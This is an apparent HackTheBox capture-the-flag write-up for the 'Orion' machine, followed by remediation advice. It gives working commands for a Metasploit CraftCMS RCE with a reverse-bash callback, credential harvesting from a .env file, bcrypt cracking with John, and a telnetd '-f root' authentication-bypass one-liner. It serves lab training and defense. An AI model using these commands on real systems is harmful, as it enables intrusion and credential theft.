# HackTheBox — Orion Write-Up
![](images/1.png)
## Machine Information

| Property | Details |
|---|---|
| Machine | Orion |
| Platform | HackTheBox |
| Difficulty | Very Easy |
| Operating System | Linux |
| Initial Access | CraftCMS RCE |
| Privilege Escalation | Telnetd Authentication Bypass |

## 1. Introduction

Orion is a Very Easy Linux machine on HackTheBox. The attack path involves identifying an outdated CraftCMS installation, exploiting a pre-authentication remote code execution vulnerability, and obtaining access to the underlying server.

After establishing an initial shell, we discover database credentials in the application's environment configuration file. These credentials allow us to access MySQL and retrieve a user's password hash. Using John the Ripper, we recover the plaintext password and gain SSH access as `adam`.

For the final stage, local enumeration reveals a Telnet service listening on localhost. The installed Telnet daemon is vulnerable to CVE-2026-24061, allowing us to bypass authentication and obtain root access.

---

## 2. Reconnaissance

### 2.1 Port Scanning

We start by scanning the target to identify available network services and gather basic version information.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ sudo nmap -sC -sV 10.129.224.146
```

The scan identifies two accessible ports:

| Port | Service | Description |
|---|---|---|
| 22 | SSH | Secure Shell |
| 80 | HTTP | Web server |

Since the target hosts a web application, we proceed with HTTP enumeration.

### 2.2 Configuring the Hostname

We add the target IP address and its hostname to the local hosts file.

```bash
iamwhoiam@stp369:~$ echo "10.129.224.146 orion.htb" | sudo tee -a /etc/hosts
```

This allows us to access the website using `orion.htb` instead of its IP address.

### 2.3 Web Directory Enumeration

Next, we use Gobuster to discover accessible directories and interesting application paths.

```bash
iamwhoiam@stp369:~$ gobuster dir -u http://orion.htb -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-110000.txt
```

During enumeration, we identify an administrative login page:

```text
/admin/login
```

The login interface also reveals that the website is running **CraftCMS version 5.6.16**.

This version information becomes important because the installed release is affected by a critical vulnerability.

---

## 3. Initial Access — CVE-2025-32432

### 3.1 Vulnerability Overview

The identified CraftCMS version is affected by CVE-2025-32432.

This vulnerability allows unauthenticated remote code execution through insecure deserialization in the asset transformation functionality.

| Property | Details |
|---|---|
| CVE | CVE-2025-32432 |
| Severity | Critical |
| CVSS | 10.0 |
| Affected Software | CraftCMS |
| Vulnerability Type | Insecure Deserialization |
| Impact | Unauthenticated Remote Code Execution |

The vulnerable functionality is associated with the following endpoint:

```text
/assets/generate-transform
```

Because the target is running an affected version, we investigate the available Metasploit module.

### 3.2 Exploitation Using Metasploit

First, launch Metasploit.

```bash
iamwhoiam@stp369:~$ msfconsole
```

Search for or load the CraftCMS exploit module:

```text
msf6 > use exploit/linux/http/craftcms_preauth_rce_cve_2025_32432
```

Configure the target and reverse connection settings:

```text
msf6 exploit(...) > set RHOST http://orion.htb/admin/login
msf6 exploit(...) > set target 0
msf6 exploit(...) > set payload php/unix/cmd/reverse_bash
msf6 exploit(...) > set LHOST 10.10.14.5
msf6 exploit(...) > set LPORT 5555
```

Here, `LHOST` should be the attacking machine's active HTB VPN address.

After configuring the options, execute the exploit:

```text
msf6 exploit(...) > run
```

Once the exploit succeeds, interact with the session:

```text
msf6 exploit(...) > sessions
msf6 exploit(...) > sessions -i 1
```

We obtain command execution under the web server account.

```text
www-data@orion:~$
```

**Initial access achieved:** We now have a foothold as `www-data`.

---

## 4. Credential Discovery

### 4.1 Locating the Environment Configuration

With access to the server, we begin examining the application's files.

Environment configuration files are worth checking because they frequently contain database connection information and other application secrets.

We locate the CraftCMS configuration file:

```bash
www-data@orion:~$ cat /var/www/html/craft/.env
```

The file contains the following configuration:

```text
CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=orion
CRAFT_DB_USER=root
CRAFT_DB_PASSWORD=SuperSecureCraft123Pass!
```

The database credentials provide an opportunity to investigate the application's stored user information.

### 4.2 Connecting to MySQL

We connect to the local MySQL service using the recovered credentials.

```bash
www-data@orion:~$ mysql -u root -p
```

Enter the password when prompted:

```text
SuperSecureCraft123Pass!
```

After authentication, enumerate the available databases:

```sql
SHOW DATABASES;
```

Select the application's database:

```sql
USE orion;
```

List the available tables:

```sql
SHOW TABLES;
```

We then examine the user records:

```sql
SELECT * FROM users;
```

### 4.3 Extracting the Password Hash

The users table contains an account belonging to `adam`.

The relevant information is:

| Field | Value |
|---|---|
| Username | adam |
| Email | adam@orion.htb |
| Password | Bcrypt hash |

The recovered password hash is:

```text
$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS
```

Since the password is stored as a bcrypt hash, we can attempt offline password recovery using John the Ripper.

### 4.4 Cracking the Hash with John

First, save the extracted hash into a file.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ echo '$2y$13$e9zuohgFZzGtbQalcn9Mz.5PJbjxobO0GMbXo8NHp3P/B42LUg0lS' > hash.txt
```

Run John using the RockYou wordlist:

```bash
iamwhoiam@stp369:~$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

After successfully recovering the password, display the result:

```bash
iamwhoiam@stp369:~$ john --show hash.txt
```

The recovered password is:

```text
darkangel
```

We now have valid credentials for the `adam` account.

---

## 5. User Access

### 5.1 SSH Authentication

Since SSH is accessible on port 22, we test the recovered credentials against the remote account.

**Attacker Machine:**

```bash
iamwhoiam@stp369:~$ ssh adam@10.129.224.146
```

Enter the recovered password when prompted:

```text
darkangel
```

Authentication succeeds, providing an interactive SSH session.

```text
adam@orion:~$
```

### 5.2 Retrieving the User Flag

We navigate to the user's home directory and read the flag.

```bash
adam@orion:~$ cat user.txt
```

The user flag is successfully retrieved.

---

## 6. Privilege Escalation — CVE-2026-24061

### 6.1 Enumerating Local Services

With access as `adam`, we continue investigating the machine for locally accessible services.

We use `ss` to display listening TCP and UDP sockets:

```bash
adam@orion:~$ ss -tlnup
```

An interesting discovery is that port 23 is listening on the loopback interface:

```text
127.0.0.1:23
```

This indicates that a Telnet service is running locally but is not directly exposed through the target's external network interface.

We investigate the installed Telnet implementation.

### 6.2 Identifying the Telnet Version

Check the installed Telnet version:

```bash
adam@orion:~$ telnet --version
```

The output identifies:

```text
GNU inetutils telnetd 2.7
```

This is important because the installed version is associated with CVE-2026-24061.

### 6.3 Understanding CVE-2026-24061

CVE-2026-24061 is an authentication bypass vulnerability affecting GNU Inetutils telnetd.

The vulnerability involves improper handling of the `USER` environment variable.

An attacker can manipulate the environment variable so that the Telnet authentication process receives an unexpected argument.

The `-f` option can be used to bypass the normal authentication requirement for the specified user.

When abused in the vulnerable configuration, this can result in unauthorized access to the root account.

| Property | Details |
|---|---|
| CVE | CVE-2026-24061 |
| Service | GNU Inetutils telnetd |
| Version | 2.7 |
| Vulnerability | Authentication Bypass |
| Impact | Unauthorized Root Access |

### 6.4 Exploiting the Telnet Service

Since Telnet is listening on localhost, we can connect to it directly from our existing SSH session.

We set the `USER` environment variable and initiate the Telnet connection:

```bash
adam@orion:~$ USER="-f root" telnet -a 127.0.0.1
```

The manipulated environment variable causes the vulnerable Telnet authentication process to treat the supplied argument as an authentication-bypass option.

If successful, the connection provides access to the root account without requiring the root password.

We can verify the current identity:

```bash
root@orion:~# whoami
```

Output:

```text
root
```

**Privilege escalation successful!**

### 6.5 Retrieving the Root Flag

Finally, access the root flag:

```bash
root@orion:~# cat /root/root.txt
```

The root flag is successfully retrieved.

---

## 7. Flags Summary

| Flag | Location | Status |
|---|---|---|
| User Flag | `/home/adam/user.txt` | Captured |
| Root Flag | `/root/root.txt` | Captured |

---

## 8. Attack Path Summary

The complete exploitation process can be summarized as follows:

```text
1. Reconnaissance
   |
   |-- Nmap identifies SSH and HTTP
   |-- Gobuster discovers /admin/login
   |-- CraftCMS version 5.6.16 identified
   |
2. Initial Foothold
   |
   |-- CVE-2025-32432
   |-- Metasploit exploitation
   |-- Remote code execution as www-data
   |
3. Credential Discovery
   |
   |-- Locate CraftCMS .env
   |-- Recover MySQL credentials
   |-- Enumerate users table
   |-- Extract Adam's bcrypt hash
   |-- Crack password using John
   |
4. User Access
   |
   |-- SSH as adam
   |-- Retrieve user.txt
   |
5. Privilege Escalation
   |
   |-- Discover localhost Telnet service
   |-- Identify GNU Inetutils telnetd
   |-- Exploit CVE-2026-24061
   |-- Obtain root shell
   |-- Retrieve root.txt
```
![](images/2.png)
---

## 9. Tools Used

| Tool | Purpose |
|---|---|
| Nmap | Port and service enumeration |
| Gobuster | Web directory discovery |
| Metasploit | CraftCMS vulnerability exploitation |
| MySQL | Database investigation |
| John the Ripper | Password hash recovery |
| SSH | Remote user access |
| Telnet | Local service exploitation |

---

## 10. Lessons Learned

1. **Web application enumeration:** Identifying the exact CraftCMS version helped determine the appropriate vulnerability to investigate.

2. **Configuration file security:** Environment files can expose sensitive information when improperly protected.

3. **Password security:** Database password hashes should be protected with strong, unique passwords and appropriate password policies.

4. **Internal service enumeration:** Services listening only on localhost can still introduce serious security risks after an initial compromise.

5. **Patch management:** Keeping web applications, operating systems, and network services updated is essential to reducing exposure to known vulnerabilities.

6. **Defense in depth:** A compromised web application should not automatically provide access to database credentials or privileged operating system accounts.

---

## 11. Remediation

**CraftCMS vulnerability:**
- Upgrade CraftCMS to a release containing the CVE-2025-32432 security fix.
- Restrict access to vulnerable asset transformation functionality where appropriate.
- Monitor web application logs for suspicious requests.

**Sensitive configuration files:**
- Keep `.env` outside publicly accessible directories.
- Apply restrictive filesystem permissions.
- Rotate credentials if exposure is suspected.

**Password security:**
- Use unique passwords for database and Linux accounts.
- Enforce strong password policies.
- Store password hashes using secure, appropriately configured password hashing algorithms.

**Telnet authentication bypass:**
- Upgrade GNU Inetutils to a patched version.
- Disable Telnet when it is not required.
- Prefer SSH for remote administration.
- Restrict access to local services using appropriate network and service configurations.

---

## 12. Conclusion

Orion demonstrates how vulnerabilities in a web application can provide an entry point into a Linux system and how weaknesses in internal services can lead to complete system compromise.

The initial access was achieved by exploiting a vulnerable CraftCMS installation through CVE-2025-32432. After obtaining command execution as `www-data`, we discovered database credentials in the application's environment file.

Database enumeration exposed an account hash that could be recovered using John the Ripper. The recovered credentials provided SSH access as `adam`.

During privilege escalation enumeration, we identified a locally accessible Telnet service running a vulnerable GNU Inetutils version. CVE-2026-24061 allowed us to bypass authentication and obtain root access.

**Final result: Both user-level and root-level access successfully obtained.**

---

**Disclaimer:** This walkthrough is intended for educational purposes and authorized security testing environments, including HackTheBox. Never perform these activities against systems without permission.
